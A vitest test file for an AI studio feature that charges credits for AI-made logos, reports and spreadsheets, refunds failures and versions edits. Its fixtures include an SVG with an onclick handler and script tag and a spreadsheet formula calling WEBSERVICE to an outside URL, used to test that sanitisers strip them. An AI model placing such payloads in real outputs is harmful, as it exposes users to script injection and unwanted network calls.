// studio.runAiWork (client call 2026-11-07, P12): a row set to Pantara AI is made by the engine for credits, once, and refunded when it fails.
import { describe, it, expect, afterEach, vi } from "vitest";
import { sql } from "kysely";
import { db } from "@/core/db/client";
import { uuidv7 } from "@/core/ids";
import { _resetEnvForTests } from "@/core/env";
import { setEngineForTests, creditBalance, type DecisionEngine, type WorkRequest, type WorkResult } from "@/core/ports/engine";
import { quoteAiWork, runAiWork, runAiWorks, editAiWork, sizeAiChange, changeAiWork, setAiVersions } from "../acts/ai-work";
import { doAiWork, LOGO_WAIT_MS, placeOf } from "../jobs";
import { setShotsForTests } from "@/core/ports/shot";
import { aiWorkById, threadOfPlan, aiWorksOf, resultsOf, aiQuotesOf } from "../ai-queries";
import { officeOf } from "../ai-download";
import { LOGO_SLOT } from "@/core/engine/site-runtime";
import { actorFor, makeCompany, makePerson } from "../../../../tests/setup/helpers";

const LOGO = `<svg viewBox="0 0 10 10"><circle cx="5" cy="5" r="4" fill="#f60" onclick="alert(1)"/><script>alert(2)</script></svg>`;
const fake = (work: (r: WorkRequest) => Promise<WorkResult>): DecisionEngine => ({ name: "jev", async decompose() { return { outcome: "error" }; }, async answer() { return { outcome: "refused", reason: "no" }; }, work });
const seen: WorkRequest[] = [];
const ok = fake(async (r) => { seen.push(r); return { outcome: "answered", title: "Bean & Co mark", body: "A warm round mark.", svg: r.visual ? LOGO : null, sources: [], usage: { inputTokens: 10, outputTokens: 20, model: "jev-0.1" } }; });

afterEach(() => { setEngineForTests(null); seen.length = 0; });

const row = (seq: number, o: Record<string, unknown> = {}) => ({ seq, title: `Job ${seq}`, fieldId: "DS", typeCode: null, price: null, currency: "GBP", criteria: [`Check ${seq}`], scope: null, phase: "build", dependsOn: [], postedJobId: null, ...o });

async function setUp(rows: Record<string, unknown>[] = [row(1, { title: "Logo for the cafe", by: "ai", ai: { can: true, kind: "brand", what: "A logo concept" } }), row(2, { ai: { can: true, kind: "research", what: "A report" } }), row(3)]) {
  const p = await makePerson(); const co = await makeCompany(p.id);
  await db().insertInto("identity_checks").values({ id: crypto.randomUUID(), person_id: p.id, kind: "person", provider: "manual", state: "passed", checked_by: "test", checked_at: new Date() }).execute();
  const actor = await actorFor(p.id, co.id, "owner");
  const id = uuidv7();
  await db().insertInto("studio_plans").values({ id, company_id: co.id, person_id: p.id, objective: "Open a cafe in Central London", state: "draft", rows: JSON.stringify(rows) }).execute();
  const ledger = () => db().selectFrom("credit_ledger").select(["delta", "reason"]).where("company_id", "=", co.id).where("reason", "~", "^(spend|refund):ai_").orderBy("at").execute();
  return { actor, id, co, ledger };
}

/** The run started after commit and the test's own call race for the claim; whichever wins, wait until the row has landed. */
async function settled(workId: string) {
  await doAiWork(workId);
  for (let i = 0; i < 100; i++) {
    const w = await db().selectFrom("studio_ai_works").selectAll().where("id", "=", workId).executeTakeFirstOrThrow();
    if (w.state !== "running") return w;
    await new Promise((r) => setTimeout(r, 50));
  }
  throw new Error("still running");
}
/** The member's two presses: the free check, then Confirm on its price. A check that says no, or opens work already there, is the answer. */
async function ask(input: { planId: string; seq: number; redo?: boolean; versions?: number }, opts: Parameters<typeof quoteAiWork>[1]) {
  const q = await quoteAiWork(input, opts);
  if (!q.ok || (q.shows as { state?: string }).state !== "quoted") return q;
  return runAiWork({ quoteId: (q as { shows: { quoteId: string } }).shows.quoteId }, opts);
}
const workIdOf = (out: unknown) => (out as { shows: { workId: string } }).shows.workId;

describe("studio.runAiWork", () => {
  it("spends 25 credits in the same write as the work, makes it, and keeps only the safe drawing", async () => {
    setEngineForTests(ok);
    const s = await setUp();
    const out = await ask({ planId: s.id, seq: 1 }, { actor: s.actor });
    expect(out).toMatchObject({ ok: true, says: expect.stringMatching(/^Pantara AI is making Logo for the cafe/), href: expect.stringMatching(new RegExp(`^/studio/${s.id}/ai/`)) });
    const w = await settled(workIdOf(out));
    expect(w).toMatchObject({ state: "done", kind: "visual", title: "Bean & Co mark", body: "A warm round mark.", credits: 25 });
    expect(w.svg).toContain("<circle");
    expect(w.svg).not.toMatch(/onclick|script/);
    expect(w.engine_call_id).not.toBeNull();
    expect(await s.ledger()).toEqual([{ delta: -25, reason: "spend:ai_work" }]);
    expect(seen[0]).toMatchObject({ objective: "Open a cafe in Central London", title: "Logo for the cafe", what: "A logo concept", visual: true });
    expect((await aiWorkById(w.id, s.co.id))?.objective).toBe("Open a cafe in Central London");
  });

  it("the board keeps a made piece's own price, not the plan's (QA 2026-12-03: card 5 credits, board 25)", async () => {
    setEngineForTests(ok);
    const s = await setUp();
    const w = await settled(workIdOf(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })));
    await db().updateTable("studio_ai_works").set({ credits: 5 }).where("id", "=", w.id).execute();
    expect(await aiQuotesOf(s.id, s.co.id)).toEqual({ 1: 5 });
  });

  it("hands a financial model over as an Excel file too, only when its spec renders (Studio as Claude, 2026-11-26)", async () => {
    const sheet = { sheets: [{ name: "Forecast", columns: [{ header: "Month" }, { header: "Revenue", format: "currency_gbp" }], rows: [["Jan", 1000], ["Total", { f: "=SUM(B2:B2)" }]] }] };
    let spec: unknown = sheet;
    setEngineForTests(fake(async (r) => { seen.push(r); return { outcome: "answered", title: "Cafe forecast", body: "Twelve months.", svg: null, sources: [], office: spec, usage: { inputTokens: 1, outputTokens: 1, model: "jev-0.1" } }; }));
    const s = await setUp([row(1, { title: "Financial model for the cafe", by: "ai", ai: { can: true, kind: "financial model", what: "A 12-month forecast" } })]);
    const w = await settled(workIdOf(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })));
    expect(seen[0]?.office).toBe("xlsx");
    expect(w.office).toEqual({ kind: "xlsx", spec: sheet });
    expect(officeOf(w.office)?.kind).toBe("xlsx");
    spec = { sheets: [{ name: "Bad", columns: [{ header: "A" }], rows: [[{ f: "=WEBSERVICE(\"http://x\")" }]] }] };
    const again = await settled(workIdOf(await ask({ planId: s.id, seq: 1, redo: true }, { actor: s.actor })));
    expect(again).toMatchObject({ state: "done", body: "Twelve months.", office: null });
  });

  it("a second press while it runs, or after it is made, charges nothing and opens the same work; redo makes it again", async () => {
    let release!: () => void;
    const gate = new Promise<void>((r) => { release = r; });
    setEngineForTests(fake(async () => { await gate; return { outcome: "answered", title: "Report", body: "Body", svg: LOGO, sources: [] }; }));
    const s = await setUp();
    const first = await ask({ planId: s.id, seq: 1 }, { actor: s.actor });
    const again = await ask({ planId: s.id, seq: 1 }, { actor: s.actor });
    expect(again).toMatchObject({ ok: true, shows: { workId: workIdOf(first), state: "running", credits: 0 } });
    release();
    await settled(workIdOf(first));
    expect(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })).toMatchObject({ ok: true, shows: { workId: workIdOf(first), state: "done", credits: 0 } });
    const redo = await ask({ planId: s.id, seq: 1, redo: true }, { actor: s.actor });
    expect(workIdOf(redo)).not.toBe(workIdOf(first));
    await settled(workIdOf(redo));
    expect((await s.ledger()).map((l) => l.delta)).toEqual([-25, -25]);
  });

  it("a quote given before the row was made cannot be confirmed afterwards to charge for it again (PR 28 review)", async () => {
    setEngineForTests(ok);
    const s = await setUp();
    const q1 = await quoteAiWork({ planId: s.id, seq: 1 }, { actor: s.actor });
    const q2 = await quoteAiWork({ planId: s.id, seq: 1 }, { actor: s.actor }); // a second tab, or a double press on the free check
    const first = await runAiWork({ quoteId: (q1 as { shows: { quoteId: string } }).shows.quoteId }, { actor: s.actor });
    await settled(workIdOf(first));
    expect(await runAiWork({ quoteId: (q2 as { shows: { quoteId: string } }).shows.quoteId }, { actor: s.actor })).toMatchObject({ ok: true, shows: { workId: workIdOf(first), state: "done", credits: 0 } });
    expect((await s.ledger()).map((l) => l.delta)).toEqual([-25]);
  });

  it("gives the credits back once when the engine fails, and says so in words", async () => {
    setEngineForTests(fake(async () => { throw new Error("boom"); }));
    const s = await setUp();
    const out = await ask({ planId: s.id, seq: 1 }, { actor: s.actor });
    const w = await settled(workIdOf(out));
    expect(w).toMatchObject({ state: "failed", error: expect.stringMatching(/credits are back/) });
    await doAiWork(w.id); // the queue's copy finds it failed already
    expect((await s.ledger()).map((l) => [l.delta, l.reason])).toEqual([[-25, "spend:ai_work"], [25, "refund:ai_work"]]);
  });

  it("refunds a refusal too", async () => {
    setEngineForTests(fake(async () => ({ outcome: "refused", reason: "Pantara AI cannot make this piece; post it to the market instead." })));
    const s = await setUp();
    const w = await settled(workIdOf(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })));
    expect(w.error).toMatch(/^Pantara AI cannot make this piece/);
    expect((await s.ledger()).map((l) => l.delta)).toEqual([-25, 25]);
  });

  it("refuses a row set to the market, one Pantara AI cannot make, a posted row, a missing row, another company's plan, and too few credits", async () => {
    setEngineForTests(ok);
    const s = await setUp([row(1, { by: "ai", ai: { can: true, kind: "brand", what: "A logo" } }), row(2, { ai: { can: true, kind: "research", what: "A report" } }), row(3, { by: "ai" }), row(4, { by: "ai", ai: { can: false } }), row(5, { by: "ai", ai: { can: true }, postedJobId: "00000000-0000-4000-8000-0000000000aa" })]);
    expect(await ask({ planId: s.id, seq: 2 }, { actor: s.actor })).toMatchObject({ ok: false, code: "by-market" });
    expect(await ask({ planId: s.id, seq: 3 }, { actor: s.actor })).toMatchObject({ ok: false, code: "not-ai" });
    expect(await ask({ planId: s.id, seq: 4 }, { actor: s.actor })).toMatchObject({ ok: false, code: "not-ai" });
    expect(await ask({ planId: s.id, seq: 5 }, { actor: s.actor })).toMatchObject({ ok: false, code: "posted-row" });
    expect(await ask({ planId: s.id, seq: 9 }, { actor: s.actor })).toMatchObject({ ok: false, code: "not-found" });
    const other = await setUp();
    expect(await ask({ planId: s.id, seq: 1 }, { actor: other.actor })).toMatchObject({ ok: false, code: "not-found" });
    await db().insertInto("credit_ledger").values({ id: uuidv7(), company_id: s.co.id, delta: -350, balance_after: 0, reason: "spend:test" }).execute();
    expect(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })).toMatchObject({ ok: false, code: "no-credits", says: expect.stringMatching(/costs 25/) });
    expect(await db().selectFrom("studio_ai_works").select("id").where("plan_id", "=", s.id).where("state", "<>", "quoted").execute()).toHaveLength(0);
    expect(await s.ledger()).toEqual([]);
  });

  it("refuses a viewer in Pantara AI work's own words, before charging", async () => {
    setEngineForTests(ok);
    const s = await setUp();
    const viewer = await makePerson();
    await db().insertInto("memberships").values({ id: uuidv7(), person_id: viewer.id, company_id: s.co.id, role: "viewer" }).execute();
    expect(await ask({ planId: s.id, seq: 1 }, { actor: await actorFor(viewer.id, s.co.id, "viewer") })).toMatchObject({ ok: false, code: "not-allowed", says: "Only an owner or a manager can spend credits on Pantara AI work." });
    expect(await s.ledger()).toEqual([]);
  });

  it("refuses before charging when no adapter can do the work", async () => {
    setEngineForTests({ name: "rules", async decompose() { return { outcome: "error" }; }, async answer() { return { outcome: "refused", reason: "no" }; } });
    const s = await setUp();
    expect(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })).toMatchObject({ ok: false, code: "no-model" });
    expect(await s.ledger()).toEqual([]);
  });
});

const BRAND = `<svg viewBox="0 0 100 60"><circle cx="20" cy="30" r="12" fill="#c2410c"/><text id="name" x="40" y="34" fill="#1f2937">Bean</text></svg>`;
const META = { name: "Bean", working: true, tagline: null, palette: [{ name: "Ember", hex: "#c2410c" }, { name: "Ink", hex: "#1f2937" }], type: { heading: "Fraunces", body: "Inter" } };
const branded = (calls: WorkRequest[] = []) => fake(async (r) => { calls.push(r); return { outcome: "answered", title: "Bean mark", body: "## The idea\nBean, warm. Ember is #c2410c.", svg: BRAND, meta: META, sources: [] }; });

describe("studio.runAiWorks (client call 2026-11-07, run them together)", () => {
  const two = [row(1, { title: "Logo for the cafe", by: "ai", ai: { can: true, kind: "brand", what: "A logo" } }), row(2, { title: "Market research", by: "ai", ai: { can: true, kind: "research", what: "A report" } })];
  const quoteOf = async (planId: string, seq: number, actor: Parameters<typeof quoteAiWork>[1]) => ((await quoteAiWork({ planId, seq }, actor)) as { shows: { quoteId: string; credits: number } }).shows;

  it("starts every confirmed piece in one write, each charged once, and they land side by side", async () => {
    setEngineForTests(ok);
    const s = await setUp(two);
    const [a, b] = [await quoteOf(s.id, 1, { actor: s.actor }), await quoteOf(s.id, 2, { actor: s.actor })];
    await db().updateTable("studio_ai_works").set({ created_at: new Date(Date.now() - 120_000) }).where("id", "=", a!.quoteId).execute();
    const out = await runAiWorks({ planId: s.id, quoteIds: [a!.quoteId, b!.quoteId] }, { actor: s.actor });
    const stamps = await db().selectFrom("studio_ai_works").select(sql<string>`created_at::text`.as("at")).where("id", "in", [a!.quoteId, b!.quoteId]).execute();
    expect(new Set(stamps.map((r) => r.at)).size).toBe(1);
    expect(out).toMatchObject({ ok: true, says: expect.stringMatching(/^Pantara AI is making 2 pieces: /), shows: { credits: a!.credits + b!.credits } });
    const works = (out as { shows: { works: { workId: string; state: string }[] } }).shows.works;
    expect(works.map((w) => w.state)).toEqual(["running", "running"]);
    expect((await Promise.all(works.map((w) => settled(w.workId)))).map((w) => w.state)).toEqual(["done", "done"]);
    expect((await s.ledger()).map((l) => l.delta)).toEqual([-a!.credits, -b!.credits]);
    expect(await runAiWorks({ planId: s.id, quoteIds: [a!.quoteId] }, { actor: s.actor })).toMatchObject({ ok: true, shows: { credits: 0 } }); // a second press charges nothing
  });

  it("starts none when the credits cover only some, and refuses a quote from another plan", async () => {
    setEngineForTests(ok);
    const s = await setUp(two);
    const [a, b] = [await quoteOf(s.id, 1, { actor: s.actor }), await quoteOf(s.id, 2, { actor: s.actor })];
    const bal = await db().transaction().execute((t) => creditBalance(t, s.co.id)); // writes the month's grant first
    await db().insertInto("credit_ledger").values({ id: uuidv7(), company_id: s.co.id, delta: a!.credits - bal, balance_after: a!.credits, reason: "spend:test" }).execute();
    expect(await runAiWorks({ planId: s.id, quoteIds: [a!.quoteId, b!.quoteId] }, { actor: s.actor })).toMatchObject({ ok: false, code: "no-credits", says: expect.stringMatching(/none was started/) });
    expect(await db().selectFrom("studio_ai_works").select("id").where("plan_id", "=", s.id).where("state", "<>", "quoted").execute()).toHaveLength(0);
    expect(await s.ledger()).toEqual([]);
    const other = await setUp(two);
    const theirs = await quoteOf(other.id, 1, { actor: other.actor });
    expect(await runAiWorks({ planId: s.id, quoteIds: [theirs!.quoteId] }, { actor: s.actor })).toMatchObject({ ok: false, code: "not-found" });
  });

  it("a row quoted again within half an hour gets the same quote, so the price does not wander (2026-12-09)", async () => {
    setEngineForTests(ok);
    const s = await setUp(two);
    const [a, b] = [await quoteOf(s.id, 1, { actor: s.actor }), await quoteOf(s.id, 1, { actor: s.actor })];
    expect(b).toMatchObject({ quoteId: a!.quoteId, credits: a!.credits });
  });

  // @spec code review 2026-12-09 · a quote older than the row's newest made piece is never handed back for a redo
  it("make it again after a piece is made never reuses a quote from before it", async () => {
    setEngineForTests(ok);
    const s = await setUp(two);
    const old = await quoteOf(s.id, 1, { actor: s.actor });
    const made = uuidv7();
    await db().insertInto("studio_ai_works").values({ id: made, company_id: s.co.id, person_id: s.actor.personId, plan_id: s.id, seq: 1, kind: "text", title: "Made", state: "done", credits: 0 } as never).execute();
    const again = ((await quoteAiWork({ planId: s.id, seq: 1, redo: true }, { actor: s.actor })) as { shows: { quoteId: string } }).shows;
    expect(again.quoteId).not.toBe(old!.quoteId);
  });

  it("counts a row quoted twice once, so credits that cover it start it", async () => {
    setEngineForTests(ok);
    const s = await setUp(two);
    const a = await quoteOf(s.id, 1, { actor: s.actor });
    await db().updateTable("studio_ai_works").set({ created_at: new Date(Date.now() - 40 * 60e3) }).where("id", "=", a!.quoteId).execute(); // past the half hour a quote is kept for
    const b = await quoteOf(s.id, 1, { actor: s.actor });
    expect(a!.quoteId).not.toBe(b!.quoteId);
    const bal = await db().transaction().execute((t) => creditBalance(t, s.co.id));
    await db().insertInto("credit_ledger").values({ id: uuidv7(), company_id: s.co.id, delta: a!.credits - bal, balance_after: a!.credits, reason: "spend:test" }).execute();
    expect(await runAiWorks({ planId: s.id, quoteIds: [a!.quoteId, b!.quoteId] }, { actor: s.actor })).toMatchObject({ ok: true });
    expect((await s.ledger()).map((l) => l.delta)).toEqual([-a!.credits]);
  });
});

describe("versions, free edits and priced changes (client feedback 2026-11-08)", () => {
  it("brands with the company's own name, and an edit is a free new version redrawn on the server", async () => {
    const calls: WorkRequest[] = []; setEngineForTests(branded(calls));
    const s = await setUp();
    const first = await settled(workIdOf(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })));
    expect(calls[0]).toMatchObject({ company: expect.stringMatching(/^Company /) });
    expect(first.meta).toMatchObject({ name: "Bean", working: true });
    const out = await editAiWork({ workId: first.id, name: "Kiln", recolour: [{ from: "#c2410c", to: "#0b3d91" }] }, { actor: s.actor });
    expect(out).toMatchObject({ ok: true, says: expect.stringMatching(/^Saved as version 2: /) });
    const v2 = await db().selectFrom("studio_ai_works").selectAll().where("id", "=", workIdOf(out)).executeTakeFirstOrThrow();
    expect(v2).toMatchObject({ version: 2, root_id: first.id, from_id: first.id, credits: 0, state: "done", body: "## The idea\nKiln, warm. Ember is #0b3d91." });
    expect(v2.svg).toContain(">Kiln</text>"); expect(v2.svg).toContain('fill="#0b3d91"');
    expect(v2.meta).toMatchObject({ name: "Kiln", working: false, palette: [{ name: "Ember", hex: "#0b3d91" }, { name: "Ink", hex: "#1f2937" }] });
    expect(await editAiWork({ workId: v2.id, name: "Kiln" }, { actor: s.actor })).toMatchObject({ ok: false, code: "empty" });
    // the old name is replaced as a whole word only (PR 28 review)
    await db().updateTable("studio_ai_works").set({ body: "Kiln, from the Kilnworks: kilns and Kiln." }).where("id", "=", v2.id).execute();
    const v3 = await db().selectFrom("studio_ai_works").selectAll().where("id", "=", workIdOf(await editAiWork({ workId: v2.id, name: "Ash" }, { actor: s.actor }))).executeTakeFirstOrThrow();
    expect(v3.body).toBe("Ash, from the Kilnworks: kilns and Ash.");
    expect((await s.ledger()).map((l) => l.delta)).toEqual([-25]);
  });

  it("an edit costs what its price row says once one is set (call 2026-11-26, 19:03; OPEN-ASKS A1), and none without one", async () => {
    const calls: WorkRequest[] = []; setEngineForTests(branded(calls));
    const s = await setUp();
    const first = await settled(workIdOf(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })));
    await db().insertInto("credit_prices").values({ kind: "ai_edit", credits: 3 }).onConflict((o) => o.column("kind").doUpdateSet({ credits: 3 })).execute();
    try {
      const out = await editAiWork({ workId: first.id, name: "Kiln" }, { actor: s.actor });
      expect(out).toMatchObject({ ok: true, says: expect.stringMatching(/3 credits used/) });
      expect((await db().selectFrom("studio_ai_works").select("credits").where("id", "=", workIdOf(out)).executeTakeFirstOrThrow()).credits).toBe(3);
      expect((await s.ledger()).map((l) => l.delta)).toEqual([-25, -3]);
    } finally { await db().deleteFrom("credit_prices").where("kind", "=", "ai_edit").execute(); }
  });

  it("switches to another direction for free and keeps the one it left (user 2026-11-26)", async () => {
    const calls: WorkRequest[] = []; setEngineForTests(branded(calls));
    const s = await setUp();
    const first = await settled(workIdOf(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })));
    const other = '<svg viewBox="0 0 10 10"><rect width="4" height="4" fill="#c2410c"/></svg>';
    await db().updateTable("studio_ai_works").set({ meta: JSON.stringify({ ...(first.meta as object), concepts: [other] }) }).where("id", "=", first.id).execute();
    expect(await editAiWork({ workId: first.id, concept: 2 }, { actor: s.actor })).toMatchObject({ ok: false, code: "not-found" });
    const v2 = await db().selectFrom("studio_ai_works").selectAll().where("id", "=", workIdOf(await editAiWork({ workId: first.id, concept: 0 }, { actor: s.actor }))).executeTakeFirstOrThrow();
    expect(v2.svg).toContain("<rect");
    expect((v2.meta as { concepts: string[] }).concepts).toEqual([first.svg]);
    expect((v2.meta as { palette: { hex: string }[] }).palette.map((c) => c.hex)).toEqual(["#c2410c"]); // the direction's own colours (review 2026-11-27)
    expect((await s.ledger()).map((l) => l.delta)).toEqual([-25]);
  });

  it("sizes a change and shows its price before anything is spent; the confirmed change is the next version, from the one it changes", async () => {
    const calls: WorkRequest[] = []; setEngineForTests(branded(calls));
    const s = await setUp();
    const first = await settled(workIdOf(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })));
    const q = await sizeAiChange({ workId: first.id, ask: "Make the orange a bit warmer" }, { actor: s.actor });
    expect(q).toMatchObject({ ok: true, says: expect.stringMatching(/^A small tweak · 2 credits/), shows: { size: "small", credits: 2 } });
    expect((await s.ledger()).map((l) => l.delta)).toEqual([-25]);
    const quoteId = (q as { shows: { quoteId: string } }).shows.quoteId;
    const ran = await changeAiWork({ quoteId }, { actor: s.actor });
    expect(ran).toMatchObject({ ok: true, shows: { workId: quoteId, state: "running", credits: 2 } });
    expect(await changeAiWork({ quoteId }, { actor: s.actor })).toMatchObject({ ok: true, shows: { credits: 0 } }); // a second confirm spends nothing
    const v2 = await settled(quoteId);
    expect(v2).toMatchObject({ state: "done", version: 2, root_id: first.id, size: "small" });
    expect(calls[1]!.change).toMatchObject({ ask: "Make the orange a bit warmer", size: "small", svg: first.svg });
    expect((await s.ledger()).map((l) => [l.delta, l.reason])).toEqual([[-25, "spend:ai_work"], [-2, "spend:ai_change_small"]]);
  });

  it("a run cut off by a deploy is taken over within minutes; a live run's fresh claim is left alone (2026-11-28)", async () => {
    // @spec design/35 · a website sat at "About 3s left" after a deploy replaced the server mid-piece
    const calls: WorkRequest[] = []; setEngineForTests(branded(calls));
    const s = await setUp();
    const q = (await quoteAiWork({ planId: s.id, seq: 1 }, { actor: s.actor })) as { shows: { quoteId: string } };
    const id = q.shows.quoteId;
    await db().updateTable("studio_ai_works").set({ state: "running", claimed_at: new Date(Date.now() - 30_000) }).where("id", "=", id).execute();
    expect(await doAiWork(id)).toMatchObject({ done: false }); // a live run holds it: the queue looks again later
    expect(calls).toHaveLength(0);
    await db().updateTable("studio_ai_works").set({ claimed_at: new Date(Date.now() - 3 * 60_000) }).where("id", "=", id).execute();
    expect(await doAiWork(id)).toMatchObject({ done: true }); // three minutes without a heartbeat: dead, run again
    expect(calls).toHaveLength(1);
  });

  it("a new logo is drawn as the number of directions the member picked (call 2026-11-26, 17:39)", async () => {
    // @spec design/calls/2026-11-26-call-transcript 17:39 · how many copies
    const calls: WorkRequest[] = []; setEngineForTests(branded(calls));
    const s = await setUp();
    await settled(workIdOf(await ask({ planId: s.id, seq: 1, versions: 5 }, { actor: s.actor })));
    expect(calls[0]!.versions).toBe(5);
  });

  it("the card's How many versions? sets the waiting logo's directions, free; refuses another company's quote, a started piece and a report", async () => {
    // @spec design/calls/2026-11-26-call-transcript 17:39 · how many copies
    const calls: WorkRequest[] = []; setEngineForTests(branded(calls));
    const s = await setUp([row(1, { title: "Logo for the cafe", by: "ai", ai: { can: true, kind: "brand", what: "A logo concept" } }), row(2, { title: "Market research", by: "ai", ai: { can: true, kind: "research", what: "A report" } })]);
    const other = await setUp();
    const q = (await quoteAiWork({ planId: s.id, seq: 1 }, { actor: s.actor })) as { shows: { quoteId: string } };
    expect(await setAiVersions({ quoteId: q.shows.quoteId, versions: 1 }, { actor: s.actor })).toMatchObject({ ok: true, says: "1 direction, at the same price." });
    expect(await setAiVersions({ quoteId: q.shows.quoteId, versions: 5 }, { actor: other.actor })).toMatchObject({ ok: false });
    const report = (await quoteAiWork({ planId: s.id, seq: 2 }, { actor: s.actor })) as { shows: { quoteId: string } };
    expect(await setAiVersions({ quoteId: report.shows.quoteId, versions: 5 }, { actor: s.actor })).toMatchObject({ ok: false });
    await runAiWork({ quoteId: q.shows.quoteId }, { actor: s.actor });
    await settled(q.shows.quoteId);
    expect(calls.find((c) => c.visual)!.versions).toBe(1);
    expect(await setAiVersions({ quoteId: q.shows.quoteId, versions: 3 }, { actor: s.actor })).toMatchObject({ ok: false });
    expect((await s.ledger()).map((l) => l.delta)).toEqual([-25]); // the pick cost nothing: only the logo's own price
  });

  it("a file attached to the change is priced with it, kept sealed with the change, and handed to Pantara AI when it makes it (call 2026-11-26, 19:06)", async () => {
    // @spec design/calls/2026-11-26-call-transcript 19:06 · files with Request a change
    const calls: WorkRequest[] = []; setEngineForTests(branded(calls));
    const s = await setUp();
    const first = await settled(workIdOf(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })));
    const note = Buffer.from("Use our new orange: #e4572e").toString("base64");
    const q = await sizeAiChange({ workId: first.id, ask: "Use the colour in the file", files: [{ name: "brand.txt", data: note }] }, { actor: s.actor });
    expect(q).toMatchObject({ ok: true });
    const quoteId = (q as { shows: { quoteId: string } }).shows.quoteId;
    const kept = await db().selectFrom("studio_ai_work_files as wf").innerJoin("files as f", "f.id", "wf.file_id").select(["wf.name", "wf.doc_kind", "f.sealed", "f.kind"]).where("wf.work_id", "=", quoteId).execute();
    expect(kept).toEqual([{ name: "brand.txt", doc_kind: "text", sealed: true, kind: "ai_change_upload" }]);
    await changeAiWork({ quoteId }, { actor: s.actor });
    await settled(quoteId);
    expect(calls[1]!.change?.files).toEqual([expect.objectContaining({ name: "brand.txt", kind: "text", data: "Use our new orange: #e4572e" })]);
    // a file the Studio would refuse is refused here too, before anything is priced or kept
    const bad = await sizeAiChange({ workId: first.id, ask: "Use this", files: [{ name: "fake.pdf", data: note }] }, { actor: s.actor });
    expect(bad).toMatchObject({ ok: false, says: expect.stringMatching(/not a PDF/) });
  });

  it("refunds a change that fails at its own kind, and refuses a viewer, a quote of another company's and a piece still running", async () => {
    setEngineForTests(branded());
    const s = await setUp();
    const first = await settled(workIdOf(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })));
    const q = await sizeAiChange({ workId: first.id, ask: "Change the shape of the mark to a square" }, { actor: s.actor });
    expect(q).toMatchObject({ ok: true, shows: { size: "big", credits: 10 } });
    const quoteId = (q as { shows: { quoteId: string } }).shows.quoteId;
    const other = await setUp();
    expect(await changeAiWork({ quoteId }, { actor: other.actor })).toMatchObject({ ok: false, code: "not-found" });
    const viewer = await makePerson();
    await db().insertInto("memberships").values({ id: uuidv7(), person_id: viewer.id, company_id: s.co.id, role: "viewer" }).execute();
    expect(await editAiWork({ workId: first.id, name: "Kiln" }, { actor: await actorFor(viewer.id, s.co.id, "viewer") })).toMatchObject({ ok: false, code: "not-allowed" });
    setEngineForTests(fake(async () => { throw new Error("boom"); }));
    await settled(workIdOf(await changeAiWork({ quoteId }, { actor: s.actor })));
    expect((await s.ledger()).map((l) => [l.delta, l.reason])).toEqual([[-25, "spend:ai_work"], [-10, "spend:ai_change_big"], [10, "refund:ai_change_big"]]);
    // a piece with no made version yet has nothing to change
    const running = uuidv7();
    await db().insertInto("studio_ai_works").values({ id: running, company_id: s.co.id, person_id: s.actor.personId, plan_id: s.id, seq: 2, kind: "text", title: "Report", state: "running" }).execute();
    expect(await sizeAiChange({ workId: running, ask: "Shorter please" }, { actor: s.actor })).toMatchObject({ ok: false, code: "not-done" });
  });

  it("a change asked from an older version builds on the newest, and keeps its free rename (QA 2026-11-08)", async () => {
    const calls: WorkRequest[] = []; setEngineForTests(branded(calls));
    const s = await setUp();
    const v1 = await settled(workIdOf(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })));
    const v2 = workIdOf(await editAiWork({ workId: v1.id, name: "Kestrel Roasters", tagline: "Roasted on Old Street" }, { actor: s.actor }));
    const q = await sizeAiChange({ workId: v1.id, ask: "Make the orange a bit warmer" }, { actor: s.actor }); // asked from version 1's page
    const v3 = await settled(workIdOf(await changeAiWork({ quoteId: (q as { shows: { quoteId: string } }).shows.quoteId }, { actor: s.actor })));
    expect(v3).toMatchObject({ version: 3, from_id: v2, state: "done" });
    expect(calls[1]!.change).toMatchObject({ meta: expect.objectContaining({ name: "Kestrel Roasters" }) });
    // the fake answers with the first version's name, as the model did: the rename stands
    expect(v3.meta).toMatchObject({ name: "Kestrel Roasters", working: false, tagline: "Roasted on Old Street" });
    expect(v3.svg).toContain(">Kestrel Roasters</text>");
    expect(v3.svg).toContain('id="tagline"');
  });

  it("a visual piece is not done without its drawing: the drawing is asked for once more, and with none it fails and the credits come back (user report 2026-11-08)", async () => {
    const calls: WorkRequest[] = [];
    const guideOnly = (svgOnRedraw: string | null) => fake(async (r) => { calls.push(r); return r.redraw ? { outcome: "answered", title: r.title, body: "", svg: svgOnRedraw, sources: [] } : { outcome: "answered", title: "Nemo Shoes Brand Guide", body: "## The idea\nShoes.", svg: null, meta: META, sources: [] }; });
    setEngineForTests(guideOnly(null));
    const s = await setUp();
    const w = await settled(workIdOf(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })));
    expect(calls.map((c) => !!c.redraw)).toEqual([false, true]);
    expect(calls[1]!.redraw).toMatchObject({ meta: expect.objectContaining({ name: "Bean" }), body: "## The idea\nShoes." });
    expect(w).toMatchObject({ state: "failed", error: expect.stringMatching(/^The drawing didn't come out; your credits are back/), svg: null });
    expect((await s.ledger()).map((l) => [l.delta, l.reason])).toEqual([[-25, "spend:ai_work"], [25, "refund:ai_work"]]);
    // a drawing the sanitiser throws away counts as none
    calls.length = 0; setEngineForTests(guideOnly("<div>not a drawing</div>"));
    const t = await setUp();
    expect(await settled(workIdOf(await ask({ planId: t.id, seq: 1 }, { actor: t.actor })))).toMatchObject({ state: "failed" });
    // and a drawing that comes on the second ask makes it done
    calls.length = 0; setEngineForTests(guideOnly(BRAND));
    const u = await setUp();
    const ok2 = await settled(workIdOf(await ask({ planId: u.id, seq: 1 }, { actor: u.actor })));
    expect(ok2).toMatchObject({ state: "done", body: "## The idea\nShoes." });
    expect(ok2.svg).toContain('id="name"');
    expect((await u.ledger()).map((l) => l.delta)).toEqual([-25]);
  });

  it("a new logo whose words sit inside a badge is drawn once more by the 32 px rules, and a failed redraw keeps the first (owner 2026-12-03)", async () => {
